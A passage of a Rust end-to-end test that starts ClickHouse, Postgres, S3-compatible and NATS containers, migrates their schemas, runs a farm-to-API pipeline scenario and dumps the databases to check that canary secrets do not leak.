            let js = Arc::new(js);
            if js.provision(&topology()).await.is_ok() {
                let bus = BusHandles {
                    publisher: js.clone(),
                    consumers: js.clone(),
                    kv: js.clone(),
                    provisioner: js,
                    telemetry,
                };
                return Some((bus, c));
            }
        }
        assert!(Instant::now() < deadline, "nats:\n{}", dk::logs(&c));
        tokio::time::sleep(Duration::from_millis(300)).await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn farm_to_api_on_real_backends() {
    let _one = dk::stack_lock().lock().await;
    if ![dk::CLICKHOUSE_IMAGE, dk::POSTGRES_IMAGE, dk::RUSTFS_IMAGE]
        .iter()
        .all(|i| dk::available(i))
    {
        return;
    }
    let _logs = logs();
    let root = concat!(env!("CARGO_MANIFEST_DIR"), "/../..");
    let dev_xml = format!(
        "{root}/deploy/dev/clickhouse/config.d/rsh-dev.xml:/etc/clickhouse-server/config.d/rsh-dev.xml:ro"
    );
    let mem_xml = format!(
        "{root}/crates/rsh-store/tests/fixtures/clickhouse-test-memory.xml:/etc/clickhouse-server/config.d/zz-rsh-api-test.xml:ro"
    );
    let Some(ch) = dk::start(
        "e2e-ch",
        dk::CLICKHOUSE_IMAGE,
        &[
            ("CLICKHOUSE_DB", "rsh"),
            ("CLICKHOUSE_USER", "rsh"),
            ("CLICKHOUSE_PASSWORD", CH_PASSWORD),
            ("CLICKHOUSE_DEFAULT_ACCESS_MANAGEMENT", "1"),
        ],
        &[
            "--memory",
            "768m",
            "--ulimit",
            "nofile=262144:262144",
            "-v",
            &dev_xml,
            "-v",
            &mem_xml,
        ],
        8123,
    ) else {
        return;
    };
    let Some(pg) = dk::start(
        "e2e-pg",
        dk::POSTGRES_IMAGE,
        &[
            ("POSTGRES_USER", "rsh"),
            ("POSTGRES_PASSWORD", PG_PASSWORD),
            ("POSTGRES_DB", "rsh"),
        ],
        &["--memory", "256m"],
        5432,
    ) else {
        return;
    };
    let Some(s3) = dk::start(
        "e2e-s3",
        dk::RUSTFS_IMAGE,
        &[
            ("RUSTFS_ACCESS_KEY", S3_ACCESS_KEY),
            ("RUSTFS_SECRET_KEY", S3_SECRET_KEY),
            ("RUSTFS_REGION", "us-east-1"),
            ("RUSTFS_VOLUMES", "/data"),
            ("RUSTFS_ADDRESS", "0.0.0.0:9000"),
            ("RUSTFS_CONSOLE_ENABLE", "false"),
            ("RUSTFS_OBS_LOGGER_LEVEL", "warn"),
        ],
        &["--memory", "384m", "-v", "/data"],
        9000,
    ) else {
        return;
    };
    let (bus, bus_clock, nats) = match jetstream().await {
        Some((bus, c)) => {
            let clock: Arc<dyn Env> = Arc::new(SystemEnv::default());
            (bus, clock, Some(c))
        }
        None => {
            eprintln!("real: no local NATS image; the in-process bus carries the stream");
            let (bus, clock) = memory_bus();
            (bus, clock, None)
        }
    };

    let mut cfg = workers_config(StoreKind::Remote);
    if nats.is_some() {
        // The server stamps the machine's time on the scenario's fixed dates: ingest must not
        // take the difference for a farm whose clock is wrong.
        cfg.stages.insert(
            "ingest".into(),
            json!({"clock_past_secs": CENTURY_SECS, "clock_future_secs": CENTURY_SECS}),
        );
    }
    // ClickHouse expires rows by event date (credential events after 90 days by default).
    let keep = &mut cfg.store.connection.retention;
    keep.events_total_days = 20_000;
    keep.events_hot_days = 20_000;
    keep.credentials_days = 20_000;
    keep.source_rollup_days = 20_000;
    keep.aggregates_days = None;
    let c = &mut cfg.store.connection;
    c.clickhouse.url = format!("http://127.0.0.1:{}", ch.port);
    c.clickhouse.database = "rsh".into();
    c.clickhouse.user = "rsh".into();
    c.clickhouse.password = rsh_store::Secret::new(CH_PASSWORD);
    c.postgres.url = rsh_store::Secret::new(format!(
        "postgres://rsh:{PG_PASSWORD}@127.0.0.1:{}/rsh?sslmode=disable",
        pg.port
    ));
    c.postgres.max_connections = 8;
    c.s3.endpoint = format!("http://127.0.0.1:{}", s3.port);
    c.s3.region = "us-east-1".into();
    c.s3.access_key_id = S3_ACCESS_KEY.into();
    c.s3.secret_access_key = rsh_store::Secret::new(S3_SECRET_KEY);
    cfg.validate().unwrap();

    // Schema, migrations, buckets: what `just dev-migrate` does before anything starts.
    let store_env: Arc<dyn Env> = Arc::new(SystemEnv::default());
    let conn = cfg.store.connection.clone();
    let deadline = Instant::now() + Duration::from_secs(120);
    let ch_store = rsh_store::events::ClickHouseEventStore::new(
        conn.clickhouse.clone(),
        conn.retention.clone(),
        store_env.clone(),
    )
    .unwrap();
    while ch_store.ensure_schema().await.is_err() {
        assert!(Instant::now() < deadline, "clickhouse:\n{}", dk::logs(&ch));
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    while rsh_store::state::migrate(&conn.postgres).await.is_err() {
        assert!(Instant::now() < deadline, "postgres:\n{}", dk::logs(&pg));
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    let mut buckets = Vec::new();
    for kind in [
        ObjectKind::Capture,
        ObjectKind::Artifact,
        ObjectKind::Sample,
        ObjectKind::Profile,
    ] {
        let b = Arc::new(S3ObjectStore::new(&conn.s3, kind, store_env.clone()).unwrap());
        while b.ensure_bucket().await.is_err() {
            assert!(Instant::now() < deadline, "rustfs:\n{}", dk::logs(&s3));
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
        buckets.push(b as Arc<dyn Bucket>);
    }

    // The workers' stores and the API's, over the same databases and buckets.
    let workers = StoreBackends::connect(&conn, store_env.clone()).unwrap();
    let sinks = StoreSinks::build(&workers, store_env.clone(), &cfg.store.sinks).unwrap();
    let api_env: Arc<dyn Env> = Arc::new(TestEnv::new(TEST_START_UNIX_SECS + 4 * 3600, 5));
    let api = Arc::new(StoreBackend::new(
        workers.state.clone(),
        workers.events.clone(),
        conn.clickhouse.limits,
        Buckets {
            captures: buckets[0].clone(),
            artifacts: buckets[1].clone(),
            samples: buckets[2].clone(),
            profiles: buckets[3].clone(),
        },
        api_env,
        BackendLimits::default(),
    ));
    let shared = Shared { workers, api };
    let dump = || {
        let mut out = pg
            .exec(&["pg_dump", "-U", "rsh", "-d", "rsh", "--data-only"])
            .unwrap_or_default();
        let auth = ["--user", "rsh", "--password", CH_PASSWORD];
        let tables = ch
            .exec(
                &[
                    &["clickhouse-client"][..],
                    &auth[..],
                    &[
                        "--query",
                        "SELECT name FROM system.tables WHERE database = 'rsh'",
                    ][..],
                ]
                .concat(),
            )
            .unwrap_or_default();
        for t in tables.lines() {
            let q = format!("SELECT * FROM rsh.`{t}` FORMAT JSONEachRow");
            out.push_str(
                &ch.exec(&[&["clickhouse-client"][..], &auth[..], &["--query", &q][..]].concat())
                    .unwrap_or_default(),
            );
        }
        assert!(out.len() > 1000, "the dumps are empty");
        out
    };
    run(
        Run {
            label: if nats.is_some() {
                "real (JetStream)"
            } else {
                "real (in-process bus)"
            },
            cfg,
            // The events store is on the machine's clock here (S3 signing needs it).
            tail_window_secs: CENTURY_SECS,
            shared: &shared,
            sinks,
            bus,
            bus_clock,
            dump: Some(&dump),
            canaries: [PG_PASSWORD, CH_PASSWORD, S3_SECRET_KEY, NATS_PASSWORD]
                .map(str::to_owned)
                .to_vec(),
        },
        73,
    )
    .await;
    drop((ch, pg, s3, nats));
}
